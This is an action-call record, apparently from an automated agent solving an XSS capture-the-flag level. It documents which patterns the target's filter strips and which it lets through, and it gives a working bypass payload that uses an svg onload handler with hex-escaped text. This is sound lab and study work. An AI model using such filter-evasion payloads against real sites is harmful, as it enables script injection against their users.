# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## 过滤机制完整基线 (Level 15)\n\n### 被过滤的模式\n- `'XSS'` (单引号包裹的 XSS) → 完全删除，包括引号\n- `\"XSS\"` (双引号包裹的 XSS) → 完全删除，包括引号\n- `\u003cscript\u003e...\u003c/script\u003e` → 标签整体删除\n\n### 未被过滤的模式\n- `\u003csvg\u003e`、`\u003cimg\u003e` 标签 → 原样保留\n- `onload=`、`onerror=` 事件属性 → 原样保留\n- `\\x58\\x53\\x53` (JS 十六进制转义) → 原样保留\n- `'XS'+'S'` (字符串拼接) → 原样保留\n- `XXSSSS` (嵌套构造) → 原样保留（不触发过滤）\n- 裸 `XSS`（不在引号内）→ 原样保留\n\n### 成功绕过 payload\n```\nname=\"\u003e\u003csvg/onload=alert('\\x58\\x53\\x53')\u003e\n```\n响应体反射：`value=\"\"\u003e\u003csvg/onload=alert('\\x58\\x53\\x53')\u003e\"\u003e`\n浏览器执行时 `\\x58\\x53\\x53` = `XSS`，等效于 `alert('XSS')`。\n\n### 平台判定机制推测\n所有请求（无论 payload 是否被过滤）均返回 \"Failed! Try again!\"，推测平台通过 bot 访问 URL 检测 alert 执行后才返回 flag，或需要特定提交机制。","identifier":"filter_baseline_evidence","next_movements":[{"id":"xss_filter_probe","op":"done"}]}
```

